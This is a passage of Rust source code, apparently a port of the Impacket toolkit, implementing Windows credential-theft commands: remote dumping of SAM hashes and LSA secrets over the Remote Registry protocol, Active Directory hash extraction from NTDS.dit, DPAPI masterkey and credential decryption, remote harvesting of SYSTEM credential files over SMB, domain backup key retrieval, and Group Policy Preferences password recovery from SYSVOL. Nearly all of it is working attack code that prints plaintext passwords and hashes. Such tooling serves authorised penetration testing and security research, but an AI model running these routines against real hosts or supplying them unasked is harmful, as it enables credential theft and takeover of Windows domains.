/// Remote regsecrets: extracts BootKey, SAM hashes, and LSA secrets directly via [MS-RRP] without remote disk writes.
fn cmd_regsecrets(args: &[String]) {
    use impacket_core::CoreError;
    use impacket_msrpc::rrp::RrpClient;

    print!("{}", version::BANNER);
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let host = spec.effective_target_ip();

    let mut dump_security = false;
    for arg in args {
        if arg == "-security" || arg == "--security" {
            dump_security = true;
        }
    }

    println!("[*] Connecting to Remote Registry (MS-RRP) on {}", host);
    println!("[*] Extracting secrets directly via memory (zero remote disk writes)...");

    let rrp_iface = &WELL_KNOWN_INTERFACES[IFACE_RRP];
    let run = (|| -> Result<(), CoreError> {
        let transport = SmbPipeTransport::connect(
            host, &spec.domain, &spec.username, &cred, "winreg",
            rrp_iface.uuid, rrp_iface.version_major, rrp_iface.version_minor,
            spec.compat_profile, DEFAULT_TIMEOUT,
        )?;
        let mut rrp = RrpClient::new(transport);
        let report = impacket_sam::regsecrets_dump(&mut rrp)?;

        println!("[*] BootKey: {}", impacket_core::encode_hex(&report.bootkey));
        println!();
        println!("[*] Dumping SAM hashes (uid:rid:lmhash:nthash)");
        for a in &report.sam_accounts {
            println!("{}", a.to_secretsdump_line());
        }
        println!("[*] {} accounts.", report.sam_accounts.len());

        if dump_security {
            if !report.cached_logons.is_empty() {
                println!();
                println!("[*] Dumping cached domain logon information (domain/username:hash)");
                for c in &report.cached_logons {
                    println!("{}", c.format_hashcat());
                }
                println!("[*] {} cached credentials.", report.cached_logons.len());
            }
            if !report.lsa_secrets.is_empty() {
                println!();
                println!("[*] Dumping LSA Secrets");
                for s in &report.lsa_secrets {
                    if let Some(ref text) = s.secret_text {
                        println!("{}:{}", s.name, text);
                    } else {
                        println!("{}:(hex){}", s.name, impacket_core::encode_hex(&s.secret_raw));
                    }
                }
                println!("[*] {} LSA secrets.", report.lsa_secrets.len());
            }
        }
        Ok(())
    })();

    if let Err(e) = run {
        eprintln!("[-] regsecrets error: {}", e);
        std::process::exit(1);
    }
}

fn cmd_esentutl(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() {
        eprintln!("[-] usage: esentutl <DATABASE_FILE> [tables | table <NAME>]");
        std::process::exit(1);
    }
    let file = match std::fs::File::open(&args[0]) {
        Ok(f) => f,
        Err(e) => {
            eprintln!("[-] cannot open database '{}': {}", args[0], e);
            std::process::exit(1);
        }
    };
    let mut db = match impacket_sam::EseDatabase::open(file) {
        Ok(d) => d,
        Err(e) => {
            eprintln!("[-] failed to parse ESE database: {}", e);
            std::process::exit(1);
        }
    };

    println!("[*] ESE Database: {}", args[0]);
    println!("  Version   : 0x{:04x}", db.header().version);
    println!("  Revision  : 0x{:04x}", db.header().file_format_revision);
    println!("  Page Size : {} bytes", db.header().page_size);
    println!("  DB State  : {}", match db.header().db_state {
        1 => "JustCreated",
        2 => "DirtyShutdown",
        3 => "CleanShutdown",
        4 => "BeingConverted",
        _ => "Unknown",
    });
    println!();

    let subcmd = args.get(1).map(String::as_str).unwrap_or("tables");
    match subcmd {
        "table" => {
            let tname = match args.get(2) {
                Some(n) => n.as_str(),
                None => {
                    eprintln!("[-] table command requires <TABLE_NAME>");
                    std::process::exit(1);
                }
            };
            match db.read_table_records(tname) {
                Ok(records) => {
                    println!("[+] Table '{}' contains {} records:\n", tname, records.len());
                    for (i, rec) in records.iter().take(20).enumerate() {
                        println!("--- Record #{} ---", i + 1);
                        for (k, v) in rec {
                            match v {
                                impacket_sam::EseValue::Nil => {}
                                impacket_sam::EseValue::Text(s) => println!("  {}: {}", k, s),
                                impacket_sam::EseValue::ULong(u) => println!("  {}: {}", k, u),
                                impacket_sam::EseValue::Long(l) => println!("  {}: {}", k, l),
                                impacket_sam::EseValue::DateTime(dt) => println!("  {}: 0x{:016x}", k, dt),
                                impacket_sam::EseValue::Binary(b) => {
                                    if b.len() <= 32 {
                                        println!("  {}: {}", k, encode_hex(b));
                                    } else {
                                        println!("  {}: <binary {} bytes>", k, b.len());
                                    }
                                }
                                other => println!("  {}: {:?}", k, other),
                            }
                        }
                    }
                    if records.len() > 20 {
                        println!("... (truncated {} records)", records.len() - 20);
                    }
                }
                Err(e) => {
                    eprintln!("[-] failed to read table records: {}", e);
                    std::process::exit(1);
                }
            }
        }
        _ => {
            println!("[+] Catalog contains {} tables:\n", db.tables().len());
            println!("{:<30} {:<10} {:<15}", "Table Name", "Columns", "Father Page");
            println!("{:-<30} {:-<10} {:-<15}", "", "", "");
            for (tname, tdef) in db.tables() {
                println!("{:<30} {:<10} {:<15}", tname, tdef.columns.len(), tdef.father_data_page_number);
            }
        }
    }
}

fn cmd_ntdsdump(args: &[String]) {
    print!("{}", version::BANNER);
    if args.len() < 2 {
        eprintln!("[-] usage: ntdsdump <SYSTEM_HIVE_FILE> <NTDS_DIT_FILE>");
        std::process::exit(1);
    }
    let system_bytes = match std::fs::read(&args[0]) {
        Ok(b) => b,
        Err(e) => {
            eprintln!("[-] cannot read SYSTEM hive '{}': {}", args[0], e);
            std::process::exit(1);
        }
    };
    let boot_key = match impacket_sam::bootkey_from_system_hive(&system_bytes) {
        Ok(k) => k,
        Err(e) => {
            eprintln!("[-] failed to recover bootKey from SYSTEM hive: {}", e);
            std::process::exit(1);
        }
    };
    println!("[*] Recovered domain bootKey: {}", encode_hex(&boot_key));

    let file = match std::fs::File::open(&args[1]) {
        Ok(f) => f,
        Err(e) => {
            eprintln!("[-] cannot open NTDS.dit '{}': {}", args[1], e);
            std::process::exit(1);
        }
    };

    println!("[*] Parsing NTDS.dit and recovering Password Encryption Keys (PEK)...");
    let mut ntds = match impacket_sam::NtdsParser::new(file, boot_key) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("[-] failed to initialize NTDS parser: {}", e);
            std::process::exit(1);
        }
    };
    println!("[+] Decrypted {} PEK key(s)", ntds.pek_list().len());
    for (i, pek) in ntds.pek_list().iter().enumerate() {
        println!("    PEK #{}: {}", i, encode_hex(pek));
    }

    println!();
    println!("[*] Dumping Active Directory domain hashes (sAMAccountName:RID:LM:NT)");
    match ntds.dump_accounts() {
        Ok(accounts) => {
            let empty_lm = "aad3b435b51404eeaad3b435b51404ee";
            let empty_nt = "31d6cfe0d16ae931b73c59d7e0c089c0";
            for a in &accounts {
                let lm = a.lm_hash.as_ref().map(|h| encode_hex(h)).unwrap_or_else(|| empty_lm.to_string());
                let nt = a.nt_hash.as_ref().map(|h| encode_hex(h)).unwrap_or_else(|| empty_nt.to_string());
                println!("{}:{}:{}:{}::: (UAC: 0x{:08x})", a.sam_account_name, a.rid, lm, nt, a.user_account_control);
            }
            println!("[*] {} domain accounts dumped.", accounts.len());
        }
        Err(e) => {
            eprintln!("[-] failed to dump accounts: {}", e);
            std::process::exit(1);
        }
    }
}

fn cmd_dpapi(args: &[String]) {
    use impacket_core::decode_hex;
    print!("{}", version::BANNER);
    if args.is_empty() {
        eprintln!("[-] usage: dpapi <masterkey|blob|backupkeys|unprotect> [options]");
        std::process::exit(1);
    }
    let mode = args[0].to_lowercase();
    if mode == "backupkeys" || mode == "backupkey" || mode == "bkrp" {
        cmd_backupkey(&args[1..]);
        return;
    }
    if mode == "unprotect" || mode == "restore" {
        if args.len() < 3 {
            eprintln!("[-] usage: dpapi unprotect <MASTERKEY_FILE> <TARGET>");
            std::process::exit(1);
        }
        let mut restore_args = vec![args[2].clone(), "-restore".into(), args[1].clone()];
        restore_args.extend_from_slice(&args[3..]);
        cmd_backupkey(&restore_args);
        return;
    }
    if args.len() < 2 {
        eprintln!("[-] usage: dpapi <masterkey|blob> <FILE> [-key <HEX_KEY>]");
        std::process::exit(1);
    }
    let file_bytes = match std::fs::read(&args[1]) {
        Ok(b) => b,
        Err(e) => {
            eprintln!("[-] cannot read file '{}': {}", args[1], e);
            std::process::exit(1);
        }
    };

    let mut hex_key = None;
    let mut i = 2;
    while i < args.len() {
        if args[i] == "-key" && i + 1 < args.len() {
            hex_key = Some(args[i + 1].clone());
            i += 2;
        } else {
            i += 1;
        }
    }

    match mode.as_str() {
        "masterkey" => {
            let mk = if let Ok(mkf) = impacket_sam::MasterKeyFile::parse(&file_bytes) {
                println!("[*] Parsed MasterKeyFile (GUID: {})", mkf.guid);
                println!("  Version       : {}", mkf.version);
                println!("  Flags         : 0x{:08x}", mkf.flags);
                println!("  Policy        : 0x{:08x}", mkf.policy);
                println!("  MasterKeyLen  : {} bytes", mkf.master_key_bytes.len());
                println!("  BackupKeyLen  : {} bytes", mkf.backup_key_bytes.len());
                println!("  CredHistLen   : {} bytes", mkf.cred_hist_bytes.len());
                impacket_sam::MasterKey::parse(&mkf.master_key_bytes)
            } else {
                impacket_sam::MasterKey::parse(&file_bytes)
            };

            match mk {
                Ok(key_obj) => {
                    println!("[+] MasterKey Details:");
                    println!("  Version   : {}", key_obj.version);
                    println!("  Rounds    : {}", key_obj.rounds);
                    println!("  Hash Algo : 0x{:08x}", key_obj.hash_algo);
                    println!("  Crypt Algo: 0x{:08x}", key_obj.crypt_algo);
                    println!("  Salt      : {}", encode_hex(&key_obj.salt));
                    println!("  Data Len  : {} bytes", key_obj.data.len());

                    if let Some(ref khex) = hex_key {
                        let clean_hex = khex.trim_start_matches("0x").trim();
                        if let Ok(kbytes) = decode_hex(clean_hex) {
                            match key_obj.decrypt(&kbytes) {
                                Ok(decrypted) => {
                                    println!("[+] Decrypted 64-byte MasterKey: {}", encode_hex(&decrypted));
                                }
                                Err(e) => {
                                    eprintln!("[-] Decryption failed: {}", e);
                                }
                            }
                        } else {
                            eprintln!("[-] Invalid hex key string");
                        }
                    }
                }
                Err(e) => {
                    eprintln!("[-] Failed to parse MasterKey: {}", e);
                }
            }
        }
        "blob" => {
            match impacket_sam::DpapiBlob::parse(&file_bytes) {
                Ok(blob) => {
                    println!("[+] DPAPI Blob Details:");
                    println!("  Version          : {}", blob.version);
                    println!("  Description      : {}", blob.description);
                    println!("  MasterKey Version: {}", blob.master_key_version);
                    println!("  MasterKey GUID   : {}", encode_hex(&blob.guid_master_key));
                    println!("  Flags            : 0x{:08x}", blob.flags);
                    println!("  Crypt Algo       : 0x{:08x}", blob.crypt_algo);
                    println!("  Hash Algo        : 0x{:08x}", blob.hash_algo);
                    println!("  Salt             : {}", encode_hex(&blob.salt));
                    println!("  Ciphertext Len   : {} bytes", blob.data.len());

                    if let Some(ref khex) = hex_key {
                        let clean_hex = khex.trim_start_matches("0x").trim();
                        if let Ok(kbytes) = decode_hex(clean_hex) {
                            match blob.decrypt(&kbytes, None) {
                                Ok(cleartext) => {
                                    if let Ok(s) = std::str::from_utf8(&cleartext) {
                                        println!("[+] Decrypted Plaintext: {}", s);
                                    } else {
                                        println!("[+] Decrypted Plaintext (hex): {}", encode_hex(&cleartext));
                                    }
                                }
                                Err(e) => {
                                    eprintln!("[-] Blob decryption failed: {}", e);
                                }
                            }
                        } else {
                            eprintln!("[-] Invalid hex key string");
                        }
                    }
                }
                Err(e) => {
                    eprintln!("[-] Failed to parse DPAPI Blob: {}", e);
                }
            }
        }
        "credential" | "cred" => {
            match impacket_sam::CredentialFile::parse(&file_bytes) {
                Ok(cred_file) => {
                    println!("[+] Credential File Details:");
                    println!("  Version          : {}", cred_file.version);
                    println!("  MasterKey GUID   : {}", cred_file.blob.master_key_guid_str());
                    println!("  Crypt Algo       : 0x{:08x}", cred_file.blob.crypt_algo);
                    println!("  Hash Algo        : 0x{:08x}", cred_file.blob.hash_algo);
                    println!("  Description      : {}", cred_file.blob.description);

                    if let Some(ref khex) = hex_key {
                        let clean_hex = khex.trim_start_matches("0x").trim();
                        if let Ok(kbytes) = decode_hex(clean_hex) {
                            match cred_file.blob.decrypt(&kbytes, None) {
                                Ok(cleartext) => {
                                    match impacket_sam::CredentialBlob::parse(&cleartext) {
                                        Ok(cred) => {
                                            println!("[+] Decrypted Credential:");
                                            println!("  Target      : {}", cred.target);
                                            println!("  Username    : {}", cred.username);
                                            println!("  Password    : {}", cred.password_str());
                                        }
                                        Err(_) => {
                                            if let Ok(s) = std::str::from_utf8(&cleartext) {
                                                println!("[+] Decrypted Plaintext: {}", s);
                                            } else {
                                                println!("[+] Decrypted Plaintext (hex): {}", encode_hex(&cleartext));
                                            }
                                        }
                                    }
                                }
                                Err(e) => {
                                    eprintln!("[-] Decryption failed: {}", e);
                                }
                            }
                        } else {
                            eprintln!("[-] Invalid hex key string");
                        }
                    }
                }
                Err(e) => {
                    eprintln!("[-] Failed to parse Credential File: {}", e);
                }
            }
        }
        _ => {
            eprintln!("[-] unknown mode '{}', expected 'masterkey', 'blob', or 'credential'", mode);
            std::process::exit(1);
        }
    }
}

fn cmd_dpapidump(args: &[String]) {
    use impacket_core::decode_hex;
    use impacket_sam::{CredentialBlob, CredentialFile, DpapiSystem, MasterKey, MasterKeyFile};
    use impacket_smb::{SmbConnection, SmbCredential};
    use std::collections::HashMap;

    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("usage: impacket-rs dpapidump <TARGET> [options]");
        println!();
        println!("Automates extraction of Windows DPAPI credentials and MasterKeys for the SYSTEM user on a remote host.");
        println!();
        println!("positional arguments:");
        println!("  target                [[domain/]username[:password]@]<targetName or address>");
        println!();
        println!("options:");
        println!("  -hashes LM:NT         NTLM hashes for authentication");
        println!("  -key <HEX>            Pre-extracted DPAPI_SYSTEM user/machine key (skips remote LSA extraction)");
        println!("  -share <SHARE>        SMB share to access filesystem (default: C$)");
        println!("  -cred-path <PATH>     Custom directory path to scan for Credential files");
        std::process::exit(1);
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Invalid target '{}': {}", args[0], e);
            std::process::exit(1);
        }
    };

    let mut explicit_key = None;
    let mut share = "C$".to_string();
    let mut custom_cred_path = None;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-key" if i + 1 < args.len() => {
                explicit_key = Some(args[i + 1].clone());
                i += 2;
            }
            "-share" if i + 1 < args.len() => {
                share = args[i + 1].clone();
                i += 2;
            }
            "-cred-path" if i + 1 < args.len() => {
                custom_cred_path = Some(args[i + 1].clone());
                i += 2;
            }
            _ => i += 1,
        }
    }

    let host = spec.effective_target_ip();
    println!("[*] Target system: {}", host);

    let cred = if let Some(ref hashes) = spec.hashes {
        SmbCredential::NtlmHashes(hashes.clone())
    } else {
        SmbCredential::Password(
            spec.password
                .as_ref()
                .map(|p| p.expose_secret().to_string())
                .unwrap_or_default(),
        )
    };

    // 1. Obtain DPAPI_SYSTEM user/machine key
    let mut dpapi_keys: Vec<Vec<u8>> = Vec::new();
    if let Some(ref k_str) = explicit_key {
        let clean = k_str.trim_start_matches("0x").trim();
        match decode_hex(clean) {
            Ok(k) => dpapi_keys.push(k),
            Err(e) => {
                eprintln!("[-] Invalid hex in -key: {}", e);
                std::process::exit(1);
            }
        }
    } else {
        println!("[*] Extracting LSA secrets via MS-RRP on {} to retrieve DPAPI_SYSTEM key...", host);
        let rrp_iface = &WELL_KNOWN_INTERFACES[IFACE_RRP];
        let lsa_res = (|| -> Result<(), CoreError> {
            let transport = SmbPipeTransport::connect(
                host,
                &spec.domain,
                &spec.username,
                &cred,
                "winreg",
                rrp_iface.uuid,
                rrp_iface.version_major,
                rrp_iface.version_minor,
                spec.compat_profile,
                DEFAULT_TIMEOUT,
            )?;
            let mut rrp = RrpClient::new(transport);
            let report = impacket_sam::regsecrets_dump(&mut rrp)?;
            for item in report.lsa_secrets {
                if item.name.eq_ignore_ascii_case("DPAPI_SYSTEM") {
                    if let Ok(sys) = DpapiSystem::parse(&item.secret_raw) {
                        println!("[+] Retrieved DPAPI_SYSTEM secret from LSA:");
                        println!("    UserKey    : 0x{}", impacket_core::encode_hex(&sys.user_key));
                        println!("    MachineKey : 0x{}", impacket_core::encode_hex(&sys.machine_key));
                        dpapi_keys.push(sys.user_key.to_vec());
                        dpapi_keys.push(sys.machine_key.to_vec());
                    }
                }
            }
            Ok(())
        })();

        if let Err(e) = lsa_res {
            eprintln!("[-] Remote LSA secret extraction failed: {}. Provide pre-extracted key with -key <HEX>", e);
            std::process::exit(1);
        }
    }

    if dpapi_keys.is_empty() {
        eprintln!("[-] No DPAPI_SYSTEM keys available. Quitting.");
        std::process::exit(1);
    }

    // 2. Connect to SMB and scan for credential files
    println!("[*] Connecting to SMB share '{}' on {}...", share, host);
    let mut conn = match SmbConnection::connect(host, 445, spec.compat_profile, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] SMB connection failed: {}", e);
            std::process::exit(1);
        }
    };

    if let Err(e) = conn.login(&spec.domain, &spec.username, &cred, "impacket-rs") {
        eprintln!("[-] SMB login failed: {}", e);
        std::process::exit(1);
    }

    if let Err(e) = conn.tree_connect_share(host, &share) {
        eprintln!("[-] Failed to connect to share '{}': {}", share, e);
        std::process::exit(1);
    }

    let mut scan_paths = vec![
        r"Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials".to_string(),
        r"Windows\System32\config\systemprofile\AppData\Roaming\Microsoft\Credentials".to_string(),
    ];
    if let Some(cp) = custom_cred_path {
        scan_paths.push(cp);
    }

    let mut found_credentials: Vec<(String, Vec<u8>)> = Vec::new();
    for p in &scan_paths {
        println!("[*] Scanning directory: {}", p);
        if let Ok(entries) = conn.list_directory(p) {
            for entry in entries {
                if !entry.is_directory {
                    if entry.name.contains("DFBE70A7E5CC19A398EBF1B96859CE5D") {
                        continue;
                    }
                    let file_path = format!(r"{}\{}", p, entry.name);
                    if let Ok(content) = conn.read_full_file(&file_path) {
                        println!("[+] Found credential file: {} ({} bytes)", file_path, content.len());
                        found_credentials.push((file_path, content));
                    }
                }
            }
        }
    }

    if found_credentials.is_empty() {
        println!("[*] No credential files found in standard systemprofile paths.");
        return;
    }

    // 3. For each credential, resolve its MasterKey GUID and decrypt
    let mk_base_dir = r"Windows\System32\Microsoft\Protect\S-1-5-18\User";
    let mut decrypted_masterkeys: HashMap<String, [u8; 64]> = HashMap::new();

    for (cred_path, cred_bytes) in &found_credentials {
        let cred_file = match CredentialFile::parse(cred_bytes) {
            Ok(cf) => cf,
            Err(e) => {
                eprintln!("[-] Skipping corrupted credential file {}: {}", cred_path, e);
                continue;
            }
        };

        let guid_str = cred_file.blob.master_key_guid_str();
        println!("[*] Credential '{}' references MasterKey GUID: {}", cred_path, guid_str);

        if !decrypted_masterkeys.contains_key(&guid_str) {
            let mk_remote_path = format!(r"{}\{}", mk_base_dir, guid_str);
            match conn.read_full_file(&mk_remote_path) {
                Ok(mk_raw) => {
                    let mk_obj = if let Ok(mkf) = MasterKeyFile::parse(&mk_raw) {
                        MasterKey::parse(&mkf.master_key_bytes)
                    } else {
                        MasterKey::parse(&mk_raw)
                    };

                    match mk_obj {
                        Ok(mk) => {
                            let mut decrypted = None;
                            for k in &dpapi_keys {
                                if let Ok(clear) = mk.decrypt(k) {
                                    decrypted = Some(clear);
                                    break;
                                }
                            }
                            if let Some(clear_mk) = decrypted {
                                println!("[+] Successfully decrypted MasterKey {}: 0x{}", guid_str, impacket_core::encode_hex(&clear_mk));
                                decrypted_masterkeys.insert(guid_str.clone(), clear_mk);
                            } else {
                                eprintln!("[-] Failed decrypting MasterKey {} with available DPAPI_SYSTEM keys", guid_str);
                            }
                        }
                        Err(e) => eprintln!("[-] Failed parsing MasterKey {}: {}", mk_remote_path, e),
                    }
                }
                Err(e) => eprintln!("[-] Could not retrieve MasterKey file {}: {}", mk_remote_path, e),
            }
        }

        if let Some(master_key) = decrypted_masterkeys.get(&guid_str) {
            match cred_file.blob.decrypt(master_key, None) {
                Ok(clear_blob) => {
                    match CredentialBlob::parse(&clear_blob) {
                        Ok(cb) => {
                            println!();
                            println!("============================================================");
                            println!("[+] DECRYPTED CREDENTIAL: {}", cred_path);
                            println!("    Target      : {}", cb.target);
                            println!("    Username    : {}", cb.username);
                            println!("    Password    : {}", cb.password_str());
                            println!("============================================================");
                        }
                        Err(_) => {
                            if let Ok(s) = std::str::from_utf8(&clear_blob) {
                                println!("[+] Decrypted Payload: {}", s);
                            } else {
                                println!("[+] Decrypted Payload (hex): 0x{}", impacket_core::encode_hex(&clear_blob));
                            }
                        }
                    }
                }
                Err(e) => eprintln!("[-] Failed decrypting credential {} with MasterKey: {}", cred_path, e),
            }
        }
    }
}

fn cmd_backupkey(args: &[String]) {
    if args.is_empty() {
        eprintln!("Usage: impacket-rs backupkey <TARGET> [-export <PREFIX>] [-restore <FILE>]");
        std::process::exit(1);
    }

    let mut export_prefix: Option<String> = None;
    let mut restore_file: Option<String> = None;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-export" if i + 1 < args.len() => {
                export_prefix = Some(args[i + 1].clone());
                i += 2;
            }
            "-restore" if i + 1 < args.len() => {
                restore_file = Some(args[i + 1].clone());
                i += 2;
            }
            _ => i += 1,
        }
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };

    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] Authentication error: {}", e);
            std::process::exit(1);
        }
    };

    let host = spec.effective_target_ip();
    println!("[*] Connecting to DC over MS-BKRP (\\PIPE\\protected_storage) at {}...", host);
    let mut transport = match SmbPipeTransport::connect(
        host,
        &spec.domain,
        &spec.username,
        &cred,
        "protected_storage",
        BKRP_INTERFACE_UUID,
        BKRP_VERSION_MAJOR,
        BKRP_VERSION_MINOR,
        spec.compat_profile,
        DEFAULT_TIMEOUT,
    ) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Failed to connect to MS-BKRP endpoint: {}", e);
            std::process::exit(1);
        }
    };

    let mut bkrp = BkrpClient::new(&mut transport);

    // 1. If -restore <FILE> specified, unwrap MasterKey
    if let Some(ref path) = restore_file {
        println!("[*] Reading MasterKey file '{}'...", path);
        let file_bytes = match std::fs::read(path) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] Cannot read MasterKey file: {}", e);
                std::process::exit(1);
            }
        };

        let mkf = match impacket_sam::MasterKeyFile::parse(&file_bytes) {
            Ok(m) => m,
            Err(e) => {
                eprintln!("[-] Failed to parse MasterKeyFile header: {}", e);
                std::process::exit(1);
            }
        };

        println!("[+] Target MasterKey GUID: {}", mkf.guid);
        let wrapped_data = if !mkf.domain_key_bytes.is_empty() {
            println!("[*] Using DomainKey ({} bytes) for unwrapping...", mkf.domain_key_bytes.len());
            &mkf.domain_key_bytes
        } else if !mkf.backup_key_bytes.is_empty() {
            println!("[*] Using BackupKey ({} bytes) for unwrapping...", mkf.backup_key_bytes.len());
            &mkf.backup_key_bytes
        } else {
            eprintln!("[-] MasterKey file has neither DomainKey nor BackupKey payload");
            std::process::exit(1);
        };

        println!("[*] Requesting Domain Controller to unwrap MasterKey via BACKUPKEY_RESTORE_GUID...");
        match bkrp.restore_master_key(wrapped_data) {
            Ok(unwrapped) => {
                println!("[+] Successfully unwrapped MasterKey via Domain Controller!");
                println!("[+] Decrypted 64-byte MasterKey: {}", impacket_core::encode_hex(&unwrapped));
            }
            Err(e) => {
                eprintln!("[-] Failed to restore MasterKey: {}", e);
                std::process::exit(1);
            }
        }
    }

    // 2. Query Domain Backup Public Certificate
    println!("[*] Querying Domain Backup Key Certificate via BACKUPKEY_RETRIEVE_BACKUP_KEY_GUID...");
    match bkrp.retrieve_backup_key() {
        Ok(cert_der) => {
            println!("[+] Successfully retrieved Domain Backup Key Certificate ({} bytes)", cert_der.len());
            if let Some(ref prefix) = export_prefix {
                let der_path = format!("{}.der", prefix);
                let crt_path = format!("{}.crt", prefix);

                if let Err(e) = std::fs::write(&der_path, &cert_der) {
                    eprintln!("[-] Failed to write DER certificate to '{}': {}", der_path, e);
                } else {
                    println!("[+] Saved DER certificate to '{}'", der_path);
                }

                let b64 = impacket_core::encode_base64(&cert_der);
                let mut pem = String::from("-----BEGIN CERTIFICATE-----\n");
                for chunk in b64.as_bytes().chunks(64) {
                    if let Ok(line) = std::str::from_utf8(chunk) {
                        pem.push_str(line);
                        pem.push('\n');
                    }
                }
                pem.push_str("-----END CERTIFICATE-----\n");

                if let Err(e) = std::fs::write(&crt_path, pem) {
                    eprintln!("[-] Failed to write PEM certificate to '{}': {}", crt_path, e);
                } else {
                    println!("[+] Saved PEM certificate to '{}'", crt_path);
                }
            } else {
                println!("[*] To export certificate to disk, use: -export <PREFIX>");
            }
        }
        Err(e) => {
            eprintln!("[-] Failed to retrieve Domain Backup Key Certificate: {}", e);
        }
    }
}

fn cmd_gpp_password(args: &[String]) {
    print!("{}", version::BANNER);

    let mut xml_file: Option<String> = None;
    let mut share_name = "SYSVOL".to_string();

    let mut i = 0;
    while i < args.len() {
        if (args[i] == "-xmlfile" || args[i] == "--xmlfile" || args[i] == "-file") && i + 1 < args.len() {
            xml_file = Some(args[i + 1].clone());
            i += 2;
            continue;
        }
        if (args[i] == "-share" || args[i] == "--share") && i + 1 < args.len() {
            share_name = args[i + 1].clone();
            i += 2;
            continue;
        }
        i += 1;
    }

    // 1. Offline Mode: Local GPP XML file.
    if let Some(file_path) = xml_file {
        println!("[*] Offline GPP analysis: reading {}", file_path);
        let raw_bytes = match std::fs::read(&file_path) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] Error opening {}: {}", file_path, e);
                std::process::exit(1);
            }
        };
        let xml_str = if raw_bytes.starts_with(&[0xff, 0xfe]) {
            impacket_core::decode_utf16le(&raw_bytes[2..])
                .unwrap_or_else(|_| String::from_utf8_lossy(&raw_bytes).into_owned())
        } else if raw_bytes.starts_with(&[0xef, 0xbb, 0xbf]) {
            String::from_utf8_lossy(&raw_bytes[3..]).into_owned()
        } else {
            String::from_utf8_lossy(&raw_bytes).into_owned()
        };

        match impacket_sam::parse_gpp_xml(&xml_str, &file_path) {
            Ok(creds) => {
                if creds.is_empty() {
                    println!("[*] No Group Policy Preferences credentials found in {}", file_path);
                } else {
                    println!("[+] Recovered {} GPP credential(s) from {}:", creds.len(), file_path);
                    for c in creds {
                        println!("  [+] User       : {}", c.user_name);
                        if let Some(ref n) = c.new_name {
                            println!("      New Name   : {}", n);
                        }
                        println!("      Password   : {}", c.password);
                        if let Some(ref ch) = c.changed {
                            println!("      Changed    : {}", ch);
                        }
                        if let Some(ref desc) = c.description {
                            println!("      Description: {}", desc);
                        }
                    }
                }
            }
            Err(e) => {
                eprintln!("[-] XML parse error: {}", e);
                std::process::exit(1);
            }
        }
        return;
    }

    // 2. Online Mode: SYSVOL SMB scan
    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(_) => {
            eprintln!("[-] usage: Get-GPPPassword <TARGET> [-xmlfile <PATH>] [-share <SYSVOL>] [-hashes LM:NT]");
            eprintln!("    Extracts and decrypts AES-256 cpassword attributes in Active Directory SYSVOL or local XML.");
            std::process::exit(1);
        }
    };
    let cred = match credential_from(&spec) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] {}", e);
            std::process::exit(1);
        }
    };
    let host = spec.effective_target_ip();

    let mut conn = match impacket_smb::SmbConnection::connect(host, 445, spec.compat_profile, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] SMB connect error: {}", e);
            std::process::exit(1);
        }
    };

    if let Err(e) = conn.login(&spec.domain, &spec.username, &cred, "impacket-rs") {
        eprintln!("[-] SMB authentication error: {}", e);
        std::process::exit(1);
    }

    println!("[+] Authenticated as {}\\{}", spec.domain, spec.username);
    println!("[*] Connecting to share \\\\{}\\{} ...", host, share_name);

    if let Err(e) = conn.tree_connect_share(host, &share_name) {
        eprintln!("[-] Failed to connect to share {}: {}", share_name, e);
        std::process::exit(1);
    }

    let gpp_relative_paths = [
        "MACHINE\\Preferences\\Groups\\Groups.xml",
        "USER\\Preferences\\Groups\\Groups.xml",
        "MACHINE\\Preferences\\Services\\Services.xml",
        "USER\\Preferences\\Services\\Services.xml",
        "MACHINE\\Preferences\\ScheduledTasks\\ScheduledTasks.xml",
        "USER\\Preferences\\ScheduledTasks\\ScheduledTasks.xml",
        "MACHINE\\Preferences\\Datasources\\Datasources.xml",
        "USER\\Preferences\\Datasources\\Datasources.xml",
        "MACHINE\\Preferences\\Printers\\Printers.xml",
        "USER\\Preferences\\Printers\\Printers.xml",
        "MACHINE\\Preferences\\Drives\\Drives.xml",
        "USER\\Preferences\\Drives\\Drives.xml",
    ];

    println!("[*] Enumerating Group Policy Objects in SYSVOL...");
    let mut policy_roots = Vec::new();

    if let Ok(root_entries) = conn.list_directory("") {
        for entry in root_entries {
            if entry.is_directory {
                if entry.name.eq_ignore_ascii_case("Policies") {
                    policy_roots.push("Policies".to_string());
                } else if !entry.name.starts_with('.') {
                    let sub_pol = format!("{}\\Policies", entry.name);
                    if let Ok(sub_entries) = conn.list_directory(&sub_pol) {
                        if !sub_entries.is_empty() {
                            policy_roots.push(sub_pol);
                        }
                    }
                }
            }
        }
    }

    if policy_roots.is_empty() {
        if !spec.domain.is_empty() {
            policy_roots.push(format!("{}\\Policies", spec.domain));
        } else {
            policy_roots.push("Policies".to_string());
        }
    }

    let mut total_creds = 0;

    for pol_root in &policy_roots {
        println!("[*] Scanning directory: {}", pol_root);
        let gpo_dirs = match conn.list_directory(pol_root) {
            Ok(entries) => entries,
            Err(_) => continue,
        };

        for gpo in gpo_dirs {
            if !gpo.is_directory || gpo.name.starts_with('.') {
                continue;
            }
            let gpo_path = format!("{}\\{}", pol_root, gpo.name);

